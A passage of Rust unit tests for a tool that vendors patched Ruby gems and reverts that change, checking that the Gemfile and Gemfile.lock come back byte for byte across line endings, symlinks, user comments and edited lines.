                assert!(root.join(copy_rel()).exists());
            }
        }
    }

    #[tokio::test]
    async fn revert_preserve_state_is_not_a_residual_keep() {
        let (_tmp, root, entry) = vendored_pair_for_revert().await;
        std::fs::create_dir_all(root.join(".bundle")).unwrap();
        std::fs::write(root.join(".bundle/config"), "BUNDLE_GEMFILE: Gemfile\n").unwrap();
        let read = |name: &str| std::fs::read_to_string(root.join(name)).unwrap();
        let before = (read(GEMFILE), read(GEMFILE_LOCK));
        std::fs::write(root.join("gems.rb"), &before.0).unwrap();
        std::fs::write(root.join("gems.locked"), &before.1).unwrap();
        for dry_run in [true, false] {
            let outcome = revert_gem_opts(
                &entry,
                &root,
                RevertOpts {
                    dry_run,
                    keep_artifact: true,
                },
            )
            .await;
            assert!(outcome.success && !outcome.kept_artifact, "{outcome:?}");
            assert!(outcome.warnings.is_empty(), "{outcome:?}");
            assert_eq!((read("gems.rb"), read("gems.locked")), before);
            if dry_run {
                assert_eq!((read(GEMFILE), read(GEMFILE_LOCK)), before);
            } else {
                assert_eq!(read(GEMFILE), GEMFILE_DIRECT);
                assert_eq!(read(GEMFILE_LOCK), LOCK_DIRECT);
            }
            assert!(root.join(copy_rel()).exists());
        }
    }

    #[tokio::test]
    async fn revert_an_inactive_reference_is_never_reported_removed() {
        let (_tmp, root, entry) = vendored_pair_for_revert().await;
        std::fs::create_dir_all(root.join(".bundle")).unwrap();
        std::fs::write(root.join(".bundle/config"), "BUNDLE_GEMFILE: gems.rb\n").unwrap();
        std::fs::write(root.join("gems.rb"), "gem 'rack', path: 'other'\n").unwrap();
        std::fs::write(
            root.join("gems.locked"),
            LOCK_DIRECT.replace("rack (3.2.6)", "rack (3.2.7)"),
        )
        .unwrap();
        let outcome = revert_gem(&entry, &root, false).await;
        assert!(
            outcome.success && outcome.kept_for_residual_reference(),
            "{outcome:?}"
        );
        assert!(!outcome.lock_entry_removed(), "{outcome:?}");
        let preserved = revert_gem_opts(
            &entry,
            &root,
            RevertOpts {
                keep_artifact: true,
                dry_run: false,
            },
        )
        .await;
        assert!(
            preserved.success && preserved.lock_entry_removed(),
            "{preserved:?}"
        );
        assert!(!preserved.kept_artifact);
        assert_eq!(
            std::fs::read_to_string(root.join("gems.rb")).unwrap(),
            "gem 'rack', path: 'other'\n"
        );
        assert!(root.join(copy_rel()).exists());
        assert!(std::fs::read_to_string(root.join(GEMFILE))
            .unwrap()
            .contains(&copy_rel()));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn revert_accepts_only_direct_aliases_of_the_restored_files() {
        use std::os::unix::fs::symlink;
        for alias in [true, false] {
            let (_tmp, root, entry) = vendored_pair_for_revert().await;
            std::fs::create_dir_all(root.join(".bundle")).unwrap();
            std::fs::write(root.join(".bundle/config"), "BUNDLE_GEMFILE: Gemfile\n").unwrap();
            let target = if alias { "Gemfile" } else { "other.rb" };
            std::fs::write(root.join("other.rb"), "# unrelated\n").unwrap();
            symlink(target, root.join("gems.rb")).unwrap();
            symlink("./Gemfile.lock", root.join("gems.locked")).unwrap();
            let out = revert_gem(&entry, &root, false).await;
            assert!(out.success, "{out:?}");
            assert_eq!(out.kept_for_residual_reference(), !alias, "{out:?}");
            if !alias {
                assert!(out
                    .warnings
                    .iter()
                    .any(|w| w.detail.contains("gems.rb is a symbolic link")));
                assert!(!out
                    .warnings
                    .iter()
                    .any(|w| w.detail.contains("nothing was written")));
            }
            assert_eq!(root.join(copy_rel()).exists(), !alias);
            assert_eq!(
                std::fs::read_link(root.join("gems.rb")).unwrap(),
                Path::new(target)
            );
            assert!(root.join("gems.locked").is_symlink());
            assert_eq!(
                std::fs::read_to_string(root.join("other.rb")).unwrap(),
                "# unrelated\n"
            );
            assert_eq!(
                std::fs::read_to_string(root.join(GEMFILE)).unwrap(),
                GEMFILE_DIRECT
            );
            assert_eq!(
                std::fs::read_to_string(root.join(GEMFILE_LOCK)).unwrap(),
                LOCK_DIRECT
            );
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn revert_follows_the_only_real_pair_beside_direct_aliases() {
        for moved in [false, true] {
            let (_tmp, root, entry) = vendored_pair_for_revert().await;
            for (file, renamed) in [(GEMFILE, "gems.rb"), (GEMFILE_LOCK, "gems.locked")] {
                let (target, link) = if moved {
                    std::fs::rename(root.join(file), root.join(renamed)).unwrap();
                    (renamed, file)
                } else {
                    (file, renamed)
                };
                std::os::unix::fs::symlink(target, root.join(link)).unwrap();
            }
            let out = revert_gem(&entry, &root, false).await;
            assert!(out.success && !out.kept_artifact, "{out:?}");
            assert_eq!(
                std::fs::read_to_string(root.join("gems.rb")).unwrap(),
                GEMFILE_DIRECT
            );
            assert_eq!(
                std::fs::read_to_string(root.join("gems.locked")).unwrap(),
                LOCK_DIRECT
            );
            assert_eq!(root.join(GEMFILE).is_symlink(), moved);
            assert_eq!(root.join("gems.rb").is_symlink(), !moved);
        }
    }

    #[tokio::test]
    async fn test_revert_round_trip_transitive() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TRANSITIVE, LOCK_TRANSITIVE).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success);
        let entry = entry.unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_TRANSITIVE,
            "managed block deleted, Gemfile byte-identical"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_TRANSITIVE,
            "spec block moved back, added DEPENDENCIES entry deleted"
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// #988: a comment the user appended to the wired Gemfile line keeps the
    /// line ours. Vendor's in-sync check already reads it as wired, so revert
    /// must too: both files go back to the registry form, the user's comment
    /// survives on the restored line, and the artifact is removed.
    #[tokio::test]
    async fn revert_commented_gemfile_line_restores_both_files() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success);
        let entry = entry.unwrap();

        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let wired_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        assert!(wired.contains(&format!("{wired_line}\n")), "{wired}");
        let annotated = wired.replace(
            &wired_line,
            &format!("{wired_line}  # CVE fix, do not bump"),
        );
        tokio::fs::write(root.join(GEMFILE), &annotated)
            .await
            .unwrap();

        // Vendor still reads the annotated line as wired.
        let (rerun, rerun_entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(rerun.success, "{:?}", rerun.error);
        assert!(rerun_entry.is_none(), "in sync: no new entry");

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            outcome.warnings.is_empty(),
            "an annotated wired line is not drift: {:?}",
            outcome.warnings
        );
        assert!(!outcome.kept_artifact);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT.replace(
                "gem \"rack\", \"~> 3.1\"\n",
                "gem \"rack\", \"~> 3.1\"  # CVE fix, do not bump\n"
            ),
            "registry declaration restored, the user's comment kept"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
    }

    /// #988: a comment vendor carried over from the original line, then
    /// edited by the user, is replaced by the user's version on revert;
    /// an untouched carried comment restores the original line verbatim.
    #[tokio::test]
    async fn revert_edited_carried_comment_keeps_the_users_comment() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\", require: false # pinned\n";
        for (edit, expected_line) in [
            (None, "gem \"rack\", \"~> 3.1\", require: false # pinned"),
            (
                Some("# pinned for CVE-2026-1"),
                "gem \"rack\", \"~> 3.1\", require: false # pinned for CVE-2026-1",
            ),
            (Some(""), "gem \"rack\", \"~> 3.1\", require: false"),
        ] {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
            let (result, entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.unwrap();
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            assert!(wired.contains("require: false # pinned\n"), "{wired}");
            if let Some(comment) = edit {
                let edited = if comment.is_empty() {
                    wired.replace(" # pinned\n", "\n")
                } else {
                    wired.replace("# pinned\n", &format!("{comment}\n"))
                };
                assert_ne!(edited, wired);
                tokio::fs::write(root.join(GEMFILE), &edited).await.unwrap();
            }

            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{edit:?}: {:?}", outcome.error);
            assert!(
                outcome.warnings.is_empty(),
                "{edit:?}: {:?}",
                outcome.warnings
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile.replace(
                    "gem \"rack\", \"~> 3.1\", require: false # pinned",
                    expected_line
                ),
                "{edit:?}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                LOCK_DIRECT,
                "{edit:?}"
            );
        }
    }

    /// #988: a CRLF Gemfile whose wired line gained a comment restores the
    /// original line's CRLF ending.
    #[tokio::test]
    async fn revert_commented_gemfile_line_keeps_crlf() {
        let gemfile = GEMFILE_DIRECT.replace('\n', "\r\n");
        let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_DIRECT).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let entry = entry.unwrap();
        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let wired_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"\r\n", copy_rel());
        assert!(wired.contains(&wired_line), "{wired:?}");
        let annotated = wired.replace(&wired_line, &wired_line.replace("\r\n", " # keep\r\n"));
        tokio::fs::write(root.join(GEMFILE), &annotated)
            .await
            .unwrap();

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile.replace(
                "gem \"rack\", \"~> 3.1\"\r\n",
                "gem \"rack\", \"~> 3.1\" # keep\r\n"
            )
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    /// Whether every line break in `text` is CRLF (and no CR stands alone).
    fn all_crlf(text: &str) -> bool {
        let crlf = text.matches("\r\n").count();
        crlf > 0 && crlf == text.matches('\n').count() && crlf == text.matches('\r').count()
    }

    /// #1821: the restored line keeps the original's ending unless a
    /// re-checkout changed the wired line's ending since vendor wrote it.
    /// A ledger from before #1821 recorded a bare-LF wired line beside a
    /// CRLF original; that line, untouched, still restores CRLF.
    #[test]
    fn restore_gemfile_line_ending() {
        for (live, written, original, want) in [
            ("new", "new", "orig\r", "orig\r"),
            ("new\r", "new\r", "orig\r", "orig\r"),
            ("new", "new", "orig", "orig"),
            ("new\r", "new", "orig", "orig\r"),
            ("new", "new\r", "orig\r", "orig"),
        ] {
            assert_eq!(
                restore_gemfile_line(live, written, original),
                want,
                "{live:?} {written:?} {original:?}"
            );
        }
    }

    /// #1821: vendoring over a CRLF Gemfile keeps it CRLF, for the rewired
    /// direct declaration and for the appended managed block alike, and the
    /// revert hands the file back byte for byte.
    #[tokio::test]
    async fn vendor_keeps_a_crlf_gemfile_crlf() {
        for (gemfile, lock, expected_line) in [
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                format!("gem \"rack\", \"3.2.6\", path: \"{}\"\r\n", copy_rel()),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                format!(
                    "{MANAGED_OPEN}\r\ngem \"rack\", \"3.2.6\", path: \"{}\", require: false\r\n{MANAGED_CLOSE}\r\n",
                    copy_rel()
                ),
            ),
        ] {
            let gemfile = gemfile.replace('\n', "\r\n");
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, lock).await;
            let (result, entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{:?}", result.error);
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            assert!(all_crlf(&wired), "mixed line endings: {wired:?}");
            assert!(wired.contains(&expected_line), "{wired:?}");

            let outcome = revert_gem(&entry.unwrap(), &root, false).await;
            assert!(outcome.success, "{:?}", outcome.error);
            assert!(outcome.warnings.is_empty(), "{:?}", outcome.warnings);
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
        }
    }

    /// #1821: a trailing option or comment on the rewired line keeps the
    /// CR in one place, the end of the line.
    #[test]
    fn plan_gemfile_edit_keeps_the_lines_crlf() {
        for (line, want) in [
            (
                "gem \"rack\", \"~> 3.1\"\r",
                "gem \"rack\", \"3.2.6\", path: \"p\"\r",
            ),
            (
                "gem \"rack\", \"~> 3.1\", require: false\r",
                "gem \"rack\", \"3.2.6\", path: \"p\", require: false\r",
            ),
            (
                "gem \"rack\", \"~> 3.1\", require: false # pinned\r",
                "gem \"rack\", \"3.2.6\", path: \"p\", require: false # pinned\r",
            ),
            ("gem \"rack\"\r", "gem \"rack\", \"3.2.6\", path: \"p\"\r"),
        ] {
            let text = format!("source \"https://rubygems.org\"\r\n{line}\n");
            let Ok(GemfilePlan::Rewrite { new_line, .. }) =
                plan_gemfile_edit(&text, "rack", "3.2.6", "p")
            else {
                panic!("{line:?} should rewrite");
            };
            assert_eq!(new_line, want, "{line:?}");
        }
    }

    /// #1821: re-vendoring a new patch uuid over a CRLF Gemfile's managed
    /// block still finds the fence, records the whole block as written, and
    /// a revert deletes the fence.
    #[tokio::test]
    async fn revendor_crlf_managed_block_keeps_the_fence() {
        let gemfile = GEMFILE_TRANSITIVE.replace('\n', "\r\n");
        let (_tmp, root, installed, blobs, record) = fixture(&gemfile, LOCK_TRANSITIVE).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let mut record2 = record.clone();
        record2.uuid = UUID2.to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "{:?}", r2.error);

        let new_block = format!(
            "{MANAGED_OPEN}\r\ngem \"rack\", \"3.2.6\", path: \".socket/vendor/gem/{UUID2}/rack-3.2.6\", require: false\r\n{MANAGED_CLOSE}\r\n"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            format!("{gemfile}{new_block}")
        );
        let mut entry2 = e2.unwrap();
        assert_eq!(entry2.wiring[0].action, WiringAction::Added);
        assert_eq!(
            entry2.wiring[0].new.as_ref().unwrap(),
            &Value::String(new_block)
        );

        carry_forward_originals(&e1.unwrap(), &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
    }

    /// #1821: a vendored Gemfile re-checked-out in the other line-ending
    /// style (`core.autocrlf`) reverts to the original in the style it has
    /// now, never a mix of the two.
    #[tokio::test]
    async fn revert_follows_a_recheckout_line_ending_change() {
        for (gemfile, lock) in [
            (GEMFILE_DIRECT, LOCK_DIRECT),
            (GEMFILE_TRANSITIVE, LOCK_TRANSITIVE),
        ] {
            for (vendored_nl, checkout_nl) in [("\n", "\r\n"), ("\r\n", "\n")] {
                let at_vendor = gemfile.replace('\n', vendored_nl);
                let (_tmp, root, installed, blobs, record) = fixture(&at_vendor, lock).await;
                let (result, entry, _w) =
                    unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
                assert!(result.success, "{:?}", result.error);
                let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
                let recheckout = crate::utils::line_endings::respell(&wired, checkout_nl);
                assert_ne!(recheckout, wired);
                tokio::fs::write(root.join(GEMFILE), &recheckout)
                    .await
                    .unwrap();

                let outcome = revert_gem(&entry.unwrap(), &root, false).await;
                assert!(outcome.success, "{vendored_nl:?}: {:?}", outcome.error);
                assert!(
                    outcome.warnings.is_empty(),
                    "{vendored_nl:?}: {:?}",
                    outcome.warnings
                );
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    gemfile.replace('\n', checkout_nl),
                    "{gemfile:?} vendored with {vendored_nl:?}"
                );
            }
        }
    }

    /// #988: genuine Gemfile drift (the `path:` now points at a user fork)
    /// leaves BOTH files byte-identical and keeps the artifact. Reverting
    /// the lock alone would pair a Gemfile `path:` with a rubygems.org lock,
    /// which `bundle install --frozen` refuses. A second revert does the same.
    #[tokio::test]
    async fn revert_drifted_gemfile_line_writes_neither_file() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success);
        let entry = entry.unwrap();

        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let drifted = wired.replace(&copy_rel(), "../forks/rack");
        assert_ne!(drifted, wired);
        tokio::fs::write(root.join(GEMFILE), &drifted)
            .await
            .unwrap();
        let wired_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();

        for pass in 0..2 {
            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "pass {pass}: {:?}", outcome.error);
            assert!(
                outcome.drift_skipped(),
                "pass {pass}: {:?}",
                outcome.warnings
            );
            assert!(outcome.kept_artifact, "pass {pass}");
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                drifted,
                "pass {pass}: Gemfile untouched"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                wired_lock,
                "pass {pass}: no half-revert of the lock"
            );
            assert!(root.join(copy_rel()).exists(), "pass {pass}");
        }
    }

    /// The Gemfile still routes the gem through the copy, but in a form
    /// revert won't rewrite: the pin moved off the vendored version, a
    /// statement modifier or a second statement on the wired line, the
    /// line moved into a block that picks its gems' source, or a line
    /// added inside the managed block. Drift, and neither file is written,
    /// so the lock never leaves the Gemfile's `path:` behind.
    #[tokio::test]
    async fn revert_still_wired_but_unreadable_gemfile_writes_neither_file() {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let managed_line = format!("{rack_line}, require: false");
        let cases = [
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                rack_line.replace("\"3.2.6\"", "\"3.2.7\""),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                format!("{rack_line} if ENV[\"RACK\"]"),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                format!("{rack_line}; gem \"base64\""),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                format!("{rack_line}, \">= 3\""),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                format!("source \"https://gems.example\" do\n  {rack_line}\nend"),
            ),
            (
                GEMFILE_DIRECT,
                LOCK_DIRECT,
                rack_line.clone(),
                format!("{rack_line}, require: false\ngem \"rack\", \"3.2.6\""),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                managed_line.clone(),
                format!("{managed_line}\ngem \"base64\""),
            ),
            (
                GEMFILE_TRANSITIVE,
                LOCK_TRANSITIVE,
                managed_line.clone(),
                format!("{rack_line} if ENV[\"RACK\"]"),
            ),
        ];
        for (gemfile, lock, wired_line, edited_line) in cases {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, lock).await;
            let (result, entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{:?}", result.error);
            let entry = entry.unwrap();
            let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            let edited = wired.replace(&wired_line, &edited_line);
            assert_ne!(edited, wired, "{edited_line}");
            tokio::fs::write(root.join(GEMFILE), &edited).await.unwrap();
            let wired_lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();

            let outcome = revert_gem(&entry, &root, false).await;
            assert!(outcome.success, "{edited_line}: {:?}", outcome.error);
            assert!(
                outcome.drift_skipped(),
                "{edited_line}: {:?}",
                outcome.warnings
            );
            assert!(outcome.kept_artifact, "{edited_line}");
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                edited,
                "{edited_line}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                wired_lock,
                "{edited_line}"
            );
            assert!(root.join(copy_rel()).exists(), "{edited_line}");
        }
    }

    /// Vendor rack into a project with the Gemfile `gemfile` and
    /// [`LOCK_DIRECT`] or [`LOCK_TRANSITIVE`], let the user `edit` the wired
    /// Gemfile, and revert. Returns the outcome with the pair as left.
    async fn revert_after_gemfile_edit(
        gemfile: &str,
        lock: &str,
        edit: impl Fn(&str) -> String,
    ) -> (RevertOutcome, String, String) {
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, lock).await;
        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let entry = entry.unwrap();
        let wired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        let edited = edit(&wired);
        assert_ne!(edited, wired, "the edit changes the wired Gemfile");
        tokio::fs::write(root.join(GEMFILE), &edited).await.unwrap();

        // Vendor reads the edited line as wired: the revert has to agree.
        let (rerun, rerun_entry, _) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(rerun.success, "{edited}: {:?}", rerun.error);
        assert!(rerun_entry.is_none(), "{edited}: in sync, no new entry");

        let outcome = revert_gem(&entry, &root, false).await;
        assert_eq!(
            root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            outcome.kept_artifact,
            "{edited}"
        );
        (
            outcome,
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
        )
    }

    /// #2338: the user edited the wired line (an option added, the line
    /// moved into a `group` block, the quotes switched). It still pins the
    /// vendored version at this patch's copy, so the revert takes the
    /// `path:` off, puts the pre-vendor requirement back and keeps the edit.
    #[tokio::test]
    async fn revert_edited_wired_gemfile_line_restores_the_pair_and_keeps_the_edit() {
        let rack_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        let cases: [(&str, String, &str); 10] = [
            (
                "moved into a conditional block",
                format!("if ENV[\"RACK\"]\n  {rack_line}\nend"),
                "if ENV[\"RACK\"]\n  gem \"rack\", \"~> 3.1\"\nend",
            ),
            (
                "string-keyed option added",
                format!("{rack_line}, \"require\" => false"),
                "gem \"rack\", \"~> 3.1\", \"require\" => false",
            ),
            (
                "option added",
                format!("{rack_line}, require: false"),
                "gem \"rack\", \"~> 3.1\", require: false",
            ),
            (
                "group option added",
                format!("{rack_line}, group: :web"),
                "gem \"rack\", \"~> 3.1\", group: :web",
            ),
            (
                "hash-rocket option and a comment added",
                format!("{rack_line}, :require => false # lazy"),
                "gem \"rack\", \"~> 3.1\", :require => false # lazy",
            ),
            (
                "moved into a group block",
                format!("group :test do\n  {rack_line}\nend"),
                "group :test do\n  gem \"rack\", \"~> 3.1\"\nend",
            ),
            (
                "moved into a group block, option added",
                format!("group :test do\n\t{rack_line}, require: false\nend"),
                "group :test do\n\tgem \"rack\", \"~> 3.1\", require: false\nend",
            ),
            (
                "quotes switched",
                rack_line.replace('"', "'"),
                "gem 'rack', '~> 3.1'",
            ),
            (
                "option moved before path:",
                format!(
                    "gem \"rack\", \"3.2.6\", require: false, path: \"{}\"",
                    copy_rel()
                ),
                "gem \"rack\", \"~> 3.1\", require: false",
            ),
            (
                "spacing changed",
                format!("gem  \"rack\",\"3.2.6\",path: \"{}\"", copy_rel()),
                "gem  \"rack\", \"~> 3.1\"",
            ),
        ];
        for (what, edited_line, restored_line) in cases {
            let (outcome, gemfile, lock) =
                revert_after_gemfile_edit(GEMFILE_DIRECT, LOCK_DIRECT, |wired| {
                    wired.replace(&rack_line, &edited_line)
                })
                .await;
            assert!(outcome.success, "{what}: {:?}", outcome.error);
            assert!(
                outcome.warnings.is_empty(),
                "{what}: {:?}",
                outcome.warnings
            );
            assert!(!outcome.kept_artifact, "{what}");
            assert_eq!(
                gemfile,
                GEMFILE_DIRECT.replace("gem \"rack\", \"~> 3.1\"", restored_line),
                "{what}"
            );
            assert_eq!(lock, LOCK_DIRECT, "{what}");
        }
    }

    /// #2338: the options and the comment the original line had come back
    /// as the user left them on the wired line: an option they took off
    /// stays off, one they added stays, and an untouched comment keeps the
    /// original's spacing.
    #[tokio::test]
    async fn revert_edited_wired_gemfile_line_follows_the_users_options() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\", \"< 4\", require: false   # web\n";
        let wired_line = format!(
            "gem \"rack\", \"3.2.6\", path: \"{}\", require: false # web",
            copy_rel()
        );
        let path_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"", copy_rel());
        for (edited_line, restored_line) in [
            (
                format!("{path_line}, require: false, group: :web # web"),
                "gem \"rack\", \"~> 3.1\", \"< 4\", require: false, group: :web   # web",
            ),
            (
                format!("{path_line} # web"),
                "gem \"rack\", \"~> 3.1\", \"< 4\"   # web",
            ),
            (
                format!("{path_line}, group: :web  # edge"),
                "gem \"rack\", \"~> 3.1\", \"< 4\", group: :web  # edge",
            ),
            (
                format!("{path_line}, require: false, group: :web"),
                "gem \"rack\", \"~> 3.1\", \"< 4\", require: false, group: :web",
            ),
        ] {
            let (outcome, left, lock) = revert_after_gemfile_edit(gemfile, LOCK_DIRECT, |wired| {
                assert!(wired.contains(&wired_line), "{wired}");
                wired.replace(&wired_line, &edited_line)
            })
            .await;
            assert!(outcome.success, "{edited_line}: {:?}", outcome.error);
            assert!(
                outcome.warnings.is_empty(),
                "{edited_line}: {:?}",
                outcome.warnings
            );
            assert_eq!(
                left,
                gemfile.replace(
                    "gem \"rack\", \"~> 3.1\", \"< 4\", require: false   # web",
                    restored_line
                ),
                "{edited_line}"
            );
            assert_eq!(lock, LOCK_DIRECT, "{edited_line}");
        }
    }

    /// #2338: what the original line holds beside its constraints does not
    /// stand in the way of an edited line's restore: a string-keyed option,
    /// a `;` (in a string, or ending the statement), a tab after `gem`, or
    /// another gem's line that names this one.
    #[tokio::test]
    async fn revert_edited_wired_gemfile_line_reads_the_original_as_vendor_did() {
        let path = format!("path: \"{}\"", copy_rel());
        for (original_line, wired_line, edit, restored_line) in [
            (
                "gem \"rack\", \"~> 3.1\", \"require\" => false",
                format!("gem \"rack\", \"3.2.6\", {path}, \"require\" => false"),
                ", group: :web",
                "gem \"rack\", \"~> 3.1\", \"require\" => false, group: :web",
            ),
            (
                "gem \"rack\", \"~> 3.1\", require: \"a;b\"",
                format!("gem \"rack\", \"3.2.6\", {path}, require: \"a;b\""),
                ", group: :web",
                "gem \"rack\", \"~> 3.1\", require: \"a;b\", group: :web",
            ),
            (
                "gem \"rack\", \"~> 3.1\";",
                format!("gem \"rack\", \"3.2.6\", {path}"),
                ", require: false",
                "gem \"rack\", \"~> 3.1\", require: false",
            ),
            (
                "gem\t\"rack\", \"~> 3.1\"",
                format!("gem \"rack\", \"3.2.6\", {path}"),
                ", require: false",
                "gem\t\"rack\", \"~> 3.1\", require: false",
            ),
            (
                "gem \"rack\", \"~> 3.1\"\ngem \"puma-rack\", require: \"rack\"",
                format!("gem \"rack\", \"3.2.6\", {path}"),
                ", require: false",
                "gem \"rack\", \"~> 3.1\", require: false\ngem \"puma-rack\", require: \"rack\"",
            ),
        ] {
            let gemfile =
                format!("source \"https://rubygems.org\"\n\ngem \"puma\"\n{original_line}\n");
            let (outcome, left, lock) = revert_after_gemfile_edit(&gemfile, LOCK_DIRECT, |wired| {
                assert!(wired.contains(&format!("{wired_line}\n")), "{wired}");
                wired.replace(&wired_line, &format!("{wired_line}{edit}"))
            })
            .await;
            assert!(outcome.success, "{original_line}: {:?}", outcome.error);
            assert!(
                outcome.warnings.is_empty(),
                "{original_line}: {:?}",
                outcome.warnings
            );
            assert_eq!(
                left,
                gemfile.replace(original_line, restored_line),
                "{original_line}"
            );
            assert_eq!(lock, LOCK_DIRECT, "{original_line}");
        }
    }

    /// #2338 in a CRLF Gemfile: the restored line keeps the file's ending.
    #[tokio::test]
    async fn revert_edited_wired_gemfile_line_keeps_crlf() {
        let gemfile = GEMFILE_DIRECT.replace('\n', "\r\n");
        let wired_line = format!("gem \"rack\", \"3.2.6\", path: \"{}\"\r\n", copy_rel());
        let (outcome, left, lock) = revert_after_gemfile_edit(&gemfile, LOCK_DIRECT, |wired| {
            assert!(wired.contains(&wired_line), "{wired:?}");
            wired.replace(
                &wired_line,
